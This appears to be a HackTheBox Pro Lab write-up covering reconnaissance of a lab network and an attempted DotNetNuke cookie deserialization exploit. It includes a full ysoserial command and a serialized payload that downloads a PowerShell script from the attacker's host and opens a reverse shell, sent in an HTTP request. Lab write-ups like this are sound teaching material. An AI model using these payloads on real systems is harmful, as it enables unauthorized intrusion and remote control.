# Cybernetics

> Imported from `/tmp/opencode/htb_archives/pro/CyberNatic/CyberNatic/Cybernetics.pdf`
> Category: `misc`

## Page 1

Cybernetics   is my second Pro Lab from HackTheBox . Previously, I finished
Offshore . Here is the introduction to the lab.




                                     Introduction

  1   Welcome to Cybernetics!
  2
  3   Cybernetics LLC have enlisted the services of your firm to perform a red
      team assessment on their environment. Your objective is to establish a
      foothold, pivot through the internal environment, and acquire domain
      administrator privileges in all domains.
  4
  5   Cybernetics is an immersive Active Directory environment that has gone
      through various pentest engagements in the past. As a result, the
      environment features current operating systems, with the latest patches and
      system hardening configuration applied. Can you break through?
  6
  7   Participants will be exposed to the following:
  8
  9        Web application attacks
 10        Active Directory enumeration and exploitation
 11        Kerberos abuse
 12        Phishing
 13        Privilege escalation
 14        Lateral movement
 15        Evading endpoint protections




According to the Discord Channel, because HackTheBox don't document anything,
my starting subnet is the same as offshore.


                                  Initial Foothold

I have no clue what the starting point is, but I believe it is n the 10.10.110.0/24
network.



 Host Discovery

## Page 2

To begin with, I'll try all ports against the /24 :



 1    nmap -p0- -sCV 10.10.110.0/24 -oA nmap/10.10.110.0_24-tcp-65535 -v -Pn -n




Okay, well, kill that:


 1    SYN Stealth Scan Timing: About 1.05% done; ETC: 18:06 (5:05:50 remaining)




Downgraded it to a Top 100 with -F and sped it up with -T4 :


 1    nmap 10.10.110.0/24 -oA nmap/10.10.110.0_24-tcp-100 -vv -Pn -n -F -T4




This came back with some results:


 1    Host: 10.10.110.10 ()    Ports: 80/open/tcp//http///, 443/closed/tcp//https///
        Ignored State: filtered (98)
 2    Host: 10.10.110.11 ()    Ports: 80/open/tcp//http///, 443/open/tcp//https///
        Ignored State: filtered (98)
 3    Host: 10.10.110.12 ()    Ports: 80/open/tcp//http///, 443/open/tcp//https///
        Ignored State: filtered (98)
 4    Host: 10.10.110.250 ()   Ports: 80/open/tcp//http///      Ignored State:
      filtered (99)




This essentially boils down to these four hosts:


 1    10.10.110.10
 2    10.10.110.11
 3    10.10.110.12
 4    10.10.110.250




Now, I'll kick off a bigger scan with scripts on these hosts:


 1    nmap -p0- -sCV -iL hosts/10.10.110.0_www.txt -oA nmap/10.10.110.0_www -v




This returns a lot. I'll go through each host one at a time.

## Page 3

10.110.10.10

Below is the nmap report for this host:


  1    Nmap scan report for 10.10.110.10
  2    Host is up (0.023s latency).
  3    Not shown: 65533 filtered ports
  4    PORT        STATE   SERVICE VERSION
  5    80/tcp      open    http   Microsoft IIS httpd 10.0
  6    |_http-favicon: Unknown favicon MD5: 2DE6897008EB657D2EC770FE5B909439
  7    | http-methods:
  8    |      Supported Methods: OPTIONS TRACE GET HEAD POST
  9    |_     Potentially risky methods: TRACE
 10    | http-robots.txt: 30 disallowed entries (15 shown)
 11    | /admin/ /App_Browsers/ /App_Code/ /App_Data/
 12    | /App_GlobalResources/ /bin/ /Components/ /Config/ /contest/ /controls/
 13    |_/DesktopModules/ /Documentation/ /HttpModules/ /images/ /Install/
 14    |_http-title: Home




nmap    has found some directories within robots.txt :


 1     curl -s http://10.10.110.10/robots.txt | grep llow|sort|sort -u|awk {'print
       $2'}




This will find quite a few things:


  1    /Activity-Feed/userId/
  2    /admin/
  3    /App_Browsers/
  4    /App_Code/
  5    /App_Data/
  6    /App_GlobalResources/
  7    /bin/
  8    /Components/
  9    /Config/
 10    /contest/
 11    /controls/
 12    /*/ctl/
 13    /*/ctl/
 14    /DesktopModules/
 15    /Documentation/
 16    /HttpModules/
 17    /images/
 18    /Install/

## Page 4

19      /js/
 20      /Portals/
 21      /Providers/
 22      /Resources/ContentRotator/
 23      /Resources/ControlPanel/
 24      /Resources/Dashboard/
 25      /Resources/FeedBrowser/
 26      /Resources/OpenForceAd/
 27      /Resources/Search/
 28      /Resources/Shared/
 29      /Resources/SkinWidgets/
 30      /Resources/TabStrip/
 31      /Resources/Widgets/




In addition to all of these, the Server leaks the Operating System:


 1       Microsoft IIS httpd 10.0




Googling        IIS 10.0 :




     “
     IIS 10.0 version 1809 a.k.a. version 10.0.17763 is included in Windows
     Server 2019 and Windows 10 October Update released 2018-10-02. This
     version added flags for control of HTTP/2 and OCSP Stapling per site, a
     compression API and implementing module supporting both gzip and brotli
     schemes, and a UI for configuring HSTS .




Browsing to http://10.10.110.10/ will present:




Exploring the Directories

Using this python script:


  1      #!/usr/bin/env python3
  2      import requests
  3
  4      def get_wordlist():
  5          return ["/Activity-Feed/userId/",
  6      "/admin/",

## Page 5

7   "/App_Browsers/",
  8   "/App_Code/",
  9   "/App_Data/",
 10   "/App_GlobalResources/",
 11   "/bin/",
 12   "/Components/",
 13   "/Config/",
 14   "/contest/",
 15   "/controls/",
 16   "/*/ctl/",
 17   "/*/ctl/",
 18   "/DesktopModules/",
 19   "/Documentation/",
 20   "/HttpModules/",
 21   "/images/",
 22   "/Install/",
 23   "/js/",
 24   "/Portals/",
 25   "/Providers/",
 26   "/Resources/ContentRotator/",
 27   "/Resources/ControlPanel/",
 28   "/Resources/Dashboard/",
 29   "/Resources/FeedBrowser/",
 30   "/Resources/OpenForceAd/",
 31   "/Resources/Search/",
 32   "/Resources/Shared/",
 33   "/Resources/SkinWidgets/",
 34   "/Resources/TabStrip/",
 35   "/Resources/Widgets/"]
 36
 37   def request(path):
 38        base_url = 'http://10.10.110.10'
 39        url = base_url + path
 40        try:
 41             response = requests.get(url)
 42             if response.status_code != 404:
 43                 print(f'[{response.status_code}]:\t{url}')
 44        except Exception as e:
 45             pass
 46
 47   for i in get_wordlist():
 48        request(i)




Which will result in:

## Page 6

1   [200]:   http://10.10.110.10/admin/
 2   [400]:   http://10.10.110.10/*/ctl/
 3   [400]:   http://10.10.110.10/*/ctl/
 4   [403]:   http://10.10.110.10/DesktopModules/
 5   [403]:   http://10.10.110.10/Providers/




As well as all this, I'll throw gobuster at it:


 1   gobuster dir -u http://10.10.110.10/ -w
     /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt




Nothing crazy popped out at me, and some of the files that were vulnerable to
 RCE , weren't there.




YSOSERIAL

After some poking around, I found this blog which discusses an RCE via
DNNPersonalization    parameter. The example request looks like this:

## Page 7

1   Host: www.vulnerable.host
 2   Upgrade-Insecure-Requests: 1
 3   User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like
     Gecko) Ubuntu Chromium/69.0.3497.81 Chrome/69.0.3497.81 Safari/537.36
 4   DNT: 1
 5   Accept:
     text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*
     /*;q=0.8
 6   Accept-Encoding: gzip, deflate
 7   Accept-Language: en-GB,en-US;q=0.9,en;q=0.8
 8   Cookie: dnn_IsMobile=False;DNNPersonalization=<profile><item key="foo"
     type="System.Data.Services.Internal.ExpandedWrapper`2[[System.Web.UI.ObjectSt
     ateFormatter, System.Web, Version = 4.0.0.0, Culture = neutral,
     PublicKeyToken = b03f5f7f11d50a3a],[System.Windows.Data.ObjectDataProvider,
     PresentationFramework, Version=4.0.0.0, Culture=neutral,
     PublicKeyToken=31bf3856ad364e35]], System.Data.Services, Version=4.0.0.0,
     Culture=neutral, PublicKeyToken=b77a5c561934e089">
     <ExpandedWrapperOfObjectStateFormatterObjectDataProvider xmlns:xsd="
     [http://www.w3.org/2001/XMLSchema](http://www.w3.org/2001/XMLSchema) "
     xmlns:xsi=" [http://www.w3.org/2001/XMLSchema-instance]
     (http://www.w3.org/2001/XMLSchema-instance) "><ExpandedElement/>
     <ProjectedProperty0><MethodName>Deserialize</MethodName><MethodParameters>
     <anyType
     xsi:type="xsd:string">/wEyxBEAAQAAAP////SSBmb3Jnb3QgdG8gc2F2ZSB0aGUgcGF5bG9hZ
     CB3aGVuIEkgd3JvdGUgdGhpcyBibG9nIHBvc3QgYW5kIHdhcyB0b28gYnVzeSB0byBzcGluIHVwIG
     EgbmV3IHdpbmRvd3MvZG5uIHZt=</anyType></MethodParameters><ObjectInstance
     xsi:type="ObjectStateFormatter"></ObjectInstance></ProjectedProperty0>
     </ExpandedWrapperOfObjectStateFormatterObjectDataProvider></item>
     </profile>;language=en-US;
     .ASPXANONYMOUS=AdJ_92Sn1AEkAAAAODU5YjVjZWMtOWMwYS00ZmE1LThkODgtNWI2OTA0NjZjZj
     cz0; DotNetNukeAnonymous=b8bcc886-3286-4c26-8a9a-b6d3a73c6376;
     __RequestVerificationToken=JXPAgO5sl6NtPas-
     NgSv6SDSQgqLV8eAIlRa0ihpoSVyw_MSzjHXsgJhmQSV-mfU7IZOqjDfBz-
     fhJ81upD024MEoJ2UKG_QjTSYW_tVkAzOad9tOaWjzfm2c1o1
 9   Connection: close




And a payload is generated like this:


 1   .\ysoserial.exe -p DotNetNuke -M run_command -C
      "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe iex (New-Object
     Net.WebClient).DownloadString('https://raw.githubusercontent.com/samratashok/
     nishang/master/Shells/Invoke-PowerShellTcp.ps1');Invoke-PowerShellTcp -
     Reverse -IPAddress 192.168.13.37 -Port 1337"




A new version is obtained from here: https://github.com/frohoff/ysoserial/archive/0.
0.5.zip

## Page 8

The flags from the blog are actually wrong, this is how it should be:


 1   .\ysoserial.exe -p DotNetNuke -m run_command -c
     "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe iex (New-Object
     Net.WebClient).DownloadString('http://10.10.14.9/Invoke-
     PowerShellTcp.ps1');Invoke-PowerShellTcp -Reverse -IPAddress 10.10.14.9 -Port
     1337"




This will create the payload:

## Page 9

1   <profile><item key="key"
    type="System.Data.Services.Internal.ExpandedWrapper`2[[System.Web.UI.ObjectSt
    ateFormatter, System.Web, Version=4.0.0.0, Culture=neutral,
    PublicKeyToken=b03f5f7f11d50a3a],[System.Windows.Data.ObjectDataProvider,
    PresentationFramework, Version=4.0.0.0, Culture=neutral,
    PublicKeyToken=31bf3856ad364e35]], System.Data.Services, Version=4.0.0.0,
    Culture=neutral, PublicKeyToken=b77a5c561934e089">
    <ExpandedWrapperOfObjectStateFormatterObjectDataProvider><ProjectedProperty0>
    <ObjectInstance p3:type="ObjectStateFormatter"
    xmlns:p3="http://www.w3.org/2001/XMLSchema-instance" />
    <MethodName>Deserialize</MethodName><MethodParameters><anyType
    xmlns:q1="http://www.w3.org/2001/XMLSchema" p5:type="q1:string"
    xmlns:p5="http://www.w3.org/2001/XMLSchema-
    instance">/wEyihMAAQAAAP////8BAAAAAAAAAAwCAAAASVN5c3RlbSwgVmVyc2lvbj00LjAuMC4
    wLCBDdWx0dXJlPW5ldXRyYWwsIFB1YmxpY0tleVRva2VuPWI3N2E1YzU2MTkzNGUwODkFAQAAAIQB
    U3lzdGVtLkNvbGxlY3Rpb25zLkdlbmVyaWMuU29ydGVkU2V0YDFbW1N5c3RlbS5TdHJpbmcsIG1zY
    29ybGliLCBWZXJzaW9uPTQuMC4wLjAsIEN1bHR1cmU9bmV1dHJhbCwgUHVibGljS2V5VG9rZW49Yj
    c3YTVjNTYxOTM0ZTA4OV1dBAAAAAVDb3VudAhDb21wYXJlcgdWZXJzaW9uBUl0ZW1zAAMABgiNAVN
    5c3RlbS5Db2xsZWN0aW9ucy5HZW5lcmljLkNvbXBhcmlzb25Db21wYXJlcmAxW1tTeXN0ZW0uU3Ry
    aW5nLCBtc2NvcmxpYiwgVmVyc2lvbj00LjAuMC4wLCBDdWx0dXJlPW5ldXRyYWwsIFB1YmxpY0tle
    VRva2VuPWI3N2E1YzU2MTkzNGUwODldXQgCAAAAAgAAAAkDAAAAAgAAAAkEAAAABAMAAACNAVN5c3
    RlbS5Db2xsZWN0aW9ucy5HZW5lcmljLkNvbXBhcmlzb25Db21wYXJlcmAxW1tTeXN0ZW0uU3RyaW5
    nLCBtc2NvcmxpYiwgVmVyc2lvbj00LjAuMC4wLCBDdWx0dXJlPW5ldXRyYWwsIFB1YmxpY0tleVRv
    a2VuPWI3N2E1YzU2MTkzNGUwODldXQEAAAALX2NvbXBhcmlzb24DIlN5c3RlbS5EZWxlZ2F0ZVNlc
    mlhbGl6YXRpb25Ib2xkZXIJBQAAABEEAAAAAgAAAAYGAAAAOUM6XFdpbmRvd3NcU3lzdGVtMzJcV2
    luZG93c1Bvd2VyU2hlbGxcdjEuMFxwb3dlcnNoZWxsLmV4ZQYHAAAAmgFpZXggKE5ldy1PYmplY3Q
    gTmV0LldlYkNsaWVudCkuRG93bmxvYWRTdHJpbmcoJ2h0dHA6Ly8xMC4xMC4xNC40L0ludm9rZS1Q
    b3dlclNoZWxsVGNwLnBzMScpO0ludm9rZS1Qb3dlclNoZWxsVGNwIC1SZXZlcnNlIC1JUEFkZHJlc
    3MgMTAuMTAuMTQuNCAtUG9ydCAxMzM3BAUAAAAiU3lzdGVtLkRlbGVnYXRlU2VyaWFsaXphdGlvbk
    hvbGRlcgMAAAAIRGVsZWdhdGUHbWV0aG9kMAdtZXRob2QxAwMDMFN5c3RlbS5EZWxlZ2F0ZVNlcml
    hbGl6YXRpb25Ib2xkZXIrRGVsZWdhdGVFbnRyeS9TeXN0ZW0uUmVmbGVjdGlvbi5NZW1iZXJJbmZv
    U2VyaWFsaXphdGlvbkhvbGRlci9TeXN0ZW0uUmVmbGVjdGlvbi5NZW1iZXJJbmZvU2VyaWFsaXphd
    GlvbkhvbGRlcgkIAAAACQkAAAAJCgAAAAQIAAAAMFN5c3RlbS5EZWxlZ2F0ZVNlcmlhbGl6YXRpb2
    5Ib2xkZXIrRGVsZWdhdGVFbnRyeQcAAAAEdHlwZQhhc3NlbWJseQZ0YXJnZXQSdGFyZ2V0VHlwZUF
    zc2VtYmx5DnRhcmdldFR5cGVOYW1lCm1ldGhvZE5hbWUNZGVsZWdhdGVFbnRyeQEBAgEBAQMwU3lz
    dGVtLkRlbGVnYXRlU2VyaWFsaXphdGlvbkhvbGRlcitEZWxlZ2F0ZUVudHJ5BgsAAACwAlN5c3Rlb
    S5GdW5jYDNbW1N5c3RlbS5TdHJpbmcsIG1zY29ybGliLCBWZXJzaW9uPTQuMC4wLjAsIEN1bHR1cm
    U9bmV1dHJhbCwgUHVibGljS2V5VG9rZW49Yjc3YTVjNTYxOTM0ZTA4OV0sW1N5c3RlbS5TdHJpbmc
    sIG1zY29ybGliLCBWZXJzaW9uPTQuMC4wLjAsIEN1bHR1cmU9bmV1dHJhbCwgUHVibGljS2V5VG9r
    ZW49Yjc3YTVjNTYxOTM0ZTA4OV0sW1N5c3RlbS5EaWFnbm9zdGljcy5Qcm9jZXNzLCBTeXN0ZW0sI
    FZlcnNpb249NC4wLjAuMCwgQ3VsdHVyZT1uZXV0cmFsLCBQdWJsaWNLZXlUb2tlbj1iNzdhNWM1Nj
    E5MzRlMDg5XV0GDAAAAEttc2NvcmxpYiwgVmVyc2lvbj00LjAuMC4wLCBDdWx0dXJlPW5ldXRyYWw
    sIFB1YmxpY0tleVRva2VuPWI3N2E1YzU2MTkzNGUwODkKBg0AAABJU3lzdGVtLCBWZXJzaW9uPTQu
    MC4wLjAsIEN1bHR1cmU9bmV1dHJhbCwgUHVibGljS2V5VG9rZW49Yjc3YTVjNTYxOTM0ZTA4OQYOA
    AAAGlN5c3RlbS5EaWFnbm9zdGljcy5Qcm9jZXNzBg8AAAAFU3RhcnQJEAAAAAQJAAAAL1N5c3RlbS
    5SZWZsZWN0aW9uLk1lbWJlckluZm9TZXJpYWxpemF0aW9uSG9sZGVyBwAAAAROYW1lDEFzc2VtYmx
    5TmFtZQlDbGFzc05hbWUJU2lnbmF0dXJlClNpZ25hdHVyZTIKTWVtYmVyVHlwZRBHZW5lcmljQXJn
    dW1lbnRzAQEBAQEAAwgNU3lzdGVtLlR5cGVbXQkPAAAACQ0AAAAJDgAAAAYUAAAAPlN5c3RlbS5Ea
    WFnbm9zdGljcy5Qcm9jZXNzIFN0YXJ0KFN5c3RlbS5TdHJpbmcsIFN5c3RlbS5TdHJpbmcpBhUAAA
    A+U3lzdGVtLkRpYWdub3N0aWNzLlByb2Nlc3MgU3RhcnQoU3lzdGVtLlN0cmluZywgU3lzdGVtLlN
    0cmluZykIAAAACgEKAAAACQAAAAYWAAAAB0NvbXBhcmUJDAAAAAYYAAAADVN5c3RlbS5TdHJpbmcG
    GQAAACtJbnQzMiBDb21wYXJlKFN5c3RlbS5TdHJpbmcsIFN5c3RlbS5TdHJpbmcpBhoAAAAyU3lzd

## Page 10

GVtLkludDMyIENvbXBhcmUoU3lzdGVtLlN0cmluZywgU3lzdGVtLlN0cmluZykIAAAACgEQAAAACA
      AAAAYbAAAAcVN5c3RlbS5Db21wYXJpc29uYDFbW1N5c3RlbS5TdHJpbmcsIG1zY29ybGliLCBWZXJ
      zaW9uPTQuMC4wLjAsIEN1bHR1cmU9bmV1dHJhbCwgUHVibGljS2V5VG9rZW49Yjc3YTVjNTYxOTM0
      ZTA4OV1dCQwAAAAKCQwAAAAJGAAAAAkWAAAACgs=</anyType></MethodParameters>
      </ProjectedProperty0>
      </ExpandedWrapperOfObjectStateFormatterObjectDataProvider></item></profile>




Before attempting execution, the blog says:



  “
  Then we visit a 404 page on our test site to generate the needed cookie.




After doing this, and not seeing the required parameter, lets see if this works, here
is the HTTP request:

## Page 11

1   GET / HTTP/1.1
2   Host: 10.10.110.10
3   User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:68.0) Gecko/20100101
    Firefox/68.0
4   Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
5   Accept-Language: en-US,en;q=0.5
6   Accept-Encoding: gzip, deflate
7   Referer: http://10.10.110.10/
8   Connection: close

## Page 12

9   Cookie: DNNPersonalization=<profile><item key="key"
    type="System.Data.Services.Internal.ExpandedWrapper`2[[System.Web.UI.ObjectS
    tateFormatter, System.Web, Version=4.0.0.0, Culture=neutral,
    PublicKeyToken=b03f5f7f11d50a3a],[System.Windows.Data.ObjectDataProvider,
    PresentationFramework, Version=4.0.0.0, Culture=neutral,
    PublicKeyToken=31bf3856ad364e35]], System.Data.Services, Version=4.0.0.0,
    Culture=neutral, PublicKeyToken=b77a5c561934e089">
    <ExpandedWrapperOfObjectStateFormatterObjectDataProvider>
    <ProjectedProperty0><ObjectInstance p3:type="ObjectStateFormatter"
    xmlns:p3="http://www.w3.org/2001/XMLSchema-instance" />
    <MethodName>Deserialize</MethodName><MethodParameters><anyType
    xmlns:q1="http://www.w3.org/2001/XMLSchema" p5:type="q1:string"
    xmlns:p5="http://www.w3.org/2001/XMLSchema-
    instance">/wEyihMAAQAAAP////8BAAAAAAAAAAwCAAAASVN5c3RlbSwgVmVyc2lvbj00LjAuMC
    4wLCBDdWx0dXJlPW5ldXRyYWwsIFB1YmxpY0tleVRva2VuPWI3N2E1YzU2MTkzNGUwODkFAQAAAI
    QBU3lzdGVtLkNvbGxlY3Rpb25zLkdlbmVyaWMuU29ydGVkU2V0YDFbW1N5c3RlbS5TdHJpbmcsIG
    1zY29ybGliLCBWZXJzaW9uPTQuMC4wLjAsIEN1bHR1cmU9bmV1dHJhbCwgUHVibGljS2V5VG9rZW
    49Yjc3YTVjNTYxOTM0ZTA4OV1dBAAAAAVDb3VudAhDb21wYXJlcgdWZXJzaW9uBUl0ZW1zAAMABg
    iNAVN5c3RlbS5Db2xsZWN0aW9ucy5HZW5lcmljLkNvbXBhcmlzb25Db21wYXJlcmAxW1tTeXN0ZW
    0uU3RyaW5nLCBtc2NvcmxpYiwgVmVyc2lvbj00LjAuMC4wLCBDdWx0dXJlPW5ldXRyYWwsIFB1Ym
    xpY0tleVRva2VuPWI3N2E1YzU2MTkzNGUwODldXQgCAAAAAgAAAAkDAAAAAgAAAAkEAAAABAMAAA
    CNAVN5c3RlbS5Db2xsZWN0aW9ucy5HZW5lcmljLkNvbXBhcmlzb25Db21wYXJlcmAxW1tTeXN0ZW
    0uU3RyaW5nLCBtc2NvcmxpYiwgVmVyc2lvbj00LjAuMC4wLCBDdWx0dXJlPW5ldXRyYWwsIFB1Ym
    xpY0tleVRva2VuPWI3N2E1YzU2MTkzNGUwODldXQEAAAALX2NvbXBhcmlzb24DIlN5c3RlbS5EZW
    xlZ2F0ZVNlcmlhbGl6YXRpb25Ib2xkZXIJBQAAABEEAAAAAgAAAAYGAAAAOUM6XFdpbmRvd3NcU3
    lzdGVtMzJcV2luZG93c1Bvd2VyU2hlbGxcdjEuMFxwb3dlcnNoZWxsLmV4ZQYHAAAAmgFpZXggKE
    5ldy1PYmplY3QgTmV0LldlYkNsaWVudCkuRG93bmxvYWRTdHJpbmcoJ2h0dHA6Ly8xMC4xMC4xNC
    40L0ludm9rZS1Qb3dlclNoZWxsVGNwLnBzMScpO0ludm9rZS1Qb3dlclNoZWxsVGNwIC1SZXZlcn
    NlIC1JUEFkZHJlc3MgMTAuMTAuMTQuNCAtUG9ydCAxMzM3BAUAAAAiU3lzdGVtLkRlbGVnYXRlU2
    VyaWFsaXphdGlvbkhvbGRlcgMAAAAIRGVsZWdhdGUHbWV0aG9kMAdtZXRob2QxAwMDMFN5c3RlbS
    5EZWxlZ2F0ZVNlcmlhbGl6YXRpb25Ib2xkZXIrRGVsZWdhdGVFbnRyeS9TeXN0ZW0uUmVmbGVjdG
    lvbi5NZW1iZXJJbmZvU2VyaWFsaXphdGlvbkhvbGRlci9TeXN0ZW0uUmVmbGVjdGlvbi5NZW1iZX
    JJbmZvU2VyaWFsaXphdGlvbkhvbGRlcgkIAAAACQkAAAAJCgAAAAQIAAAAMFN5c3RlbS5EZWxlZ2
    F0ZVNlcmlhbGl6YXRpb25Ib2xkZXIrRGVsZWdhdGVFbnRyeQcAAAAEdHlwZQhhc3NlbWJseQZ0YX
    JnZXQSdGFyZ2V0VHlwZUFzc2VtYmx5DnRhcmdldFR5cGVOYW1lCm1ldGhvZE5hbWUNZGVsZWdhdG
    VFbnRyeQEBAgEBAQMwU3lzdGVtLkRlbGVnYXRlU2VyaWFsaXphdGlvbkhvbGRlcitEZWxlZ2F0ZU
    VudHJ5BgsAAACwAlN5c3RlbS5GdW5jYDNbW1N5c3RlbS5TdHJpbmcsIG1zY29ybGliLCBWZXJzaW
    9uPTQuMC4wLjAsIEN1bHR1cmU9bmV1dHJhbCwgUHVibGljS2V5VG9rZW49Yjc3YTVjNTYxOTM0ZT
    A4OV0sW1N5c3RlbS5TdHJpbmcsIG1zY29ybGliLCBWZXJzaW9uPTQuMC4wLjAsIEN1bHR1cmU9bm
    V1dHJhbCwgUHVibGljS2V5VG9rZW49Yjc3YTVjNTYxOTM0ZTA4OV0sW1N5c3RlbS5EaWFnbm9zdG
    ljcy5Qcm9jZXNzLCBTeXN0ZW0sIFZlcnNpb249NC4wLjAuMCwgQ3VsdHVyZT1uZXV0cmFsLCBQdW
    JsaWNLZXlUb2tlbj1iNzdhNWM1NjE5MzRlMDg5XV0GDAAAAEttc2NvcmxpYiwgVmVyc2lvbj00Lj
    AuMC4wLCBDdWx0dXJlPW5ldXRyYWwsIFB1YmxpY0tleVRva2VuPWI3N2E1YzU2MTkzNGUwODkKBg
    0AAABJU3lzdGVtLCBWZXJzaW9uPTQuMC4wLjAsIEN1bHR1cmU9bmV1dHJhbCwgUHVibGljS2V5VG
    9rZW49Yjc3YTVjNTYxOTM0ZTA4OQYOAAAAGlN5c3RlbS5EaWFnbm9zdGljcy5Qcm9jZXNzBg8AAA
    AFU3RhcnQJEAAAAAQJAAAAL1N5c3RlbS5SZWZsZWN0aW9uLk1lbWJlckluZm9TZXJpYWxpemF0aW
    9uSG9sZGVyBwAAAAROYW1lDEFzc2VtYmx5TmFtZQlDbGFzc05hbWUJU2lnbmF0dXJlClNpZ25hdH
    VyZTIKTWVtYmVyVHlwZRBHZW5lcmljQXJndW1lbnRzAQEBAQEAAwgNU3lzdGVtLlR5cGVbXQkPAA
    AACQ0AAAAJDgAAAAYUAAAAPlN5c3RlbS5EaWFnbm9zdGljcy5Qcm9jZXNzIFN0YXJ0KFN5c3RlbS
    5TdHJpbmcsIFN5c3RlbS5TdHJpbmcpBhUAAAA+U3lzdGVtLkRpYWdub3N0aWNzLlByb2Nlc3MgU3
    RhcnQoU3lzdGVtLlN0cmluZywgU3lzdGVtLlN0cmluZykIAAAACgEKAAAACQAAAAYWAAAAB0NvbX
    BhcmUJDAAAAAYYAAAADVN5c3RlbS5TdHJpbmcGGQAAACtJbnQzMiBDb21wYXJlKFN5c3RlbS5TdH

## Page 13

JpbmcsIFN5c3RlbS5TdHJpbmcpBhoAAAAyU3lzdGVtLkludDMyIENvbXBhcmUoU3lzdGVtLlN0cm
      luZywgU3lzdGVtLlN0cmluZykIAAAACgEQAAAACAAAAAYbAAAAcVN5c3RlbS5Db21wYXJpc29uYD
      FbW1N5c3RlbS5TdHJpbmcsIG1zY29ybGliLCBWZXJzaW9uPTQuMC4wLjAsIEN1bHR1cmU9bmV1dH
      JhbCwgUHVibGljS2V5VG9rZW49Yjc3YTVjNTYxOTM0ZTA4OV1dCQwAAAAKCQwAAAAJGAAAAAkWAA
      AACgs=</anyType></MethodParameters></ProjectedProperty0>
      </ExpandedWrapperOfObjectStateFormatterObjectDataProvider></item>
      </profile>;dnn_IsMobile=False; language=en-US; USERNAME_CHANGED=;
      __RequestVerificationToken=SL6TSVc8dEA9xUHWXHcOkltYFSlF3uigspgyNXVUoyCnTEAzU
      6iI4fI0JD69tB3ozH6G0w2
 10   Upgrade-Insecure-Requests: 1




No response:


  1   HTTP/1.1 200 OK
  2   Cache-Control: no-cache
  3   Pragma: no-cache
  4   Content-Type: text/html; charset=utf-8
  5   Expires: -1
  6   Vary: Accept-Encoding
  7   Set-Cookie: dnn_IsMobile=False; path=/; HttpOnly
  8   Set-Cookie: language=en-US; path=/; HttpOnly
  9   Set-Cookie: .ASPXANONYMOUS=oWhiF-cTVanQVreBh3W-
      1XKu_MEcLSteEX_J8FkfavNpOdczN3swNOlnwjWjFTaK02cpA_DAtLw1uRSFZaxSip0cZ3zQlivi
      yG4qjwyEyMMblOPx0; expires=Sun, 21-Jun-2020 01:25:45 GMT; path=/; HttpOnly
 10   X-Frame-Options: SAMEORIGIN
 11   X-UA-Compatible: IE=edge
 12   Set-Cookie: dnn_IsMobile=False; path=/; HttpOnly
 13   Set-Cookie: language=en-US; path=/; HttpOnly
 14   Set-Cookie: .ASPXANONYMOUS=oWhiF-cTVanQVreBh3W-
      1XKu_MEcLSteEX_J8FkfavNpOdczN3swNOlnwjWjFTaK02cpA_DAtLw1uRSFZaxSip0cZ3zQlivi
      yG4qjwyEyMMblOPx0; expires=Sun, 21-Jun-2020 01:25:45 GMT; path=/; HttpOnly
 15   Set-Cookie: __RequestVerificationToken=bu-
      76Sug4pTmrmXuY8ptxwBYuM7FlwI5zLxlpU2Lo2lRa6z_ljp-Qow_7PDbogDw4gvtpg2;
      path=/; HttpOnly
 16   Date: Sun, 12 Apr 2020 14:45:45 GMT
 17   Connection: close
 18   Content-Length: 23748




Moving on.


Registration

The application allows you to register an account, but it requires verification:

## Page 14

Default logins

I used the credentials in this post , and was unable to get access.



10.110.10.11

This url , responds with a default IIS landing page. But, it is worth checking for
directories:


 1    gobuster dir -u 10.10.110.11 -w /usr/share/wordlists/dirbuster/directory-
      list-2.3-medium.txt -o 10.10.110.11_gobuster.txt




This found nothing:


  1   ===============================================================
  2   Gobuster v3.0.1
  3   by OJ Reeves (@TheColonial) & Christian Mehlmauer (@_FireFart_)
  4   ===============================================================
  5   [+] Url:             http://10.10.110.11
  6   [+] Threads:         10
  7   [+] Wordlist:        /usr/share/wordlists/dirbuster/directory-list-2.3-
      medium.txt
  8   [+] Status codes:    200,204,301,302,307,401,403
  9   [+] User Agent:      gobuster/3.0.1
 10   [+] Timeout:         10s
 11   ===============================================================
 12   2020/04/12 15:55:30 Starting gobuster
 13   ===============================================================
 14   ===============================================================
 15   2020/04/12 16:05:07 Finished
 16   ===============================================================
 17




10.110.10.12

This host lands on a 404 . Using this command:


 1    gobuster dir -u http://10.10.110.12 -w
      /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -o
      10.10.110.12_gobuster.txt

## Page 15

I was unable to find anything:


  1   ===============================================================
  2   Gobuster v3.0.1
  3   by OJ Reeves (@TheColonial) & Christian Mehlmauer (@_FireFart_)
  4   ===============================================================
  5   [+] Url:             http://10.10.110.12
  6   [+] Threads:         10
  7   [+] Wordlist:        /usr/share/wordlists/dirbuster/directory-list-2.3-
      medium.txt
  8   [+] Status codes:    200,204,301,302,307,401,403
  9   [+] User Agent:      gobuster/3.0.1
 10   [+] Timeout:         10s
 11   ===============================================================
 12   2020/04/12 16:18:57 Starting gobuster
 13   ===============================================================
 14   ===============================================================
 15   2020/04/12 16:36:34 Finished
 16   ===============================================================




I believe that 10.110.10.250 is the PFSense box, thus, out of scope. So the entry
point has to be 10.10.110.10 .



 Revisiting 10.110.10.10


Running through nikto :



  1   - Nikto v2.1.6
  2   ---------------------------------------------------------------------------
  3   + Target IP:          10.10.110.10
  4   + Target Hostname:    10.10.110.10
  5   + Target Port:        80
  6   + Start Time:         2020-04-12 16:43:22 (GMT1)
  7   ---------------------------------------------------------------------------
  8   + Server: No banner retrieved
  9   + The X-XSS-Protection header is not defined. This header can hint to the
      user agent to protect against some forms of XSS
 10   + The X-Content-Type-Options header is not set. This could allow the user
      agent to render the content of the site in a different fashion to the MIME
      type
 11   + Server banner has changed from '' to 'Microsoft-IIS/10.0' which may
      suggest a WAF, load balancer or proxy is in place
 12   + Uncommon header 'x-result-reason' found, with contents: Not Redirected
 13   + Uncommon header 'x-urlrewriter-404' found, with contents: 404 Rewritten to
      DNN Tab : 404 Error Page(Tabid:24) : Reason Requested_404

## Page 16

14      + No CGI Directories found (use '-C all' to force check all possible dirs)
 15      + Uncommon header 'x-redirect-reason' found, with contents: Unfriendly Url 2
         Requested
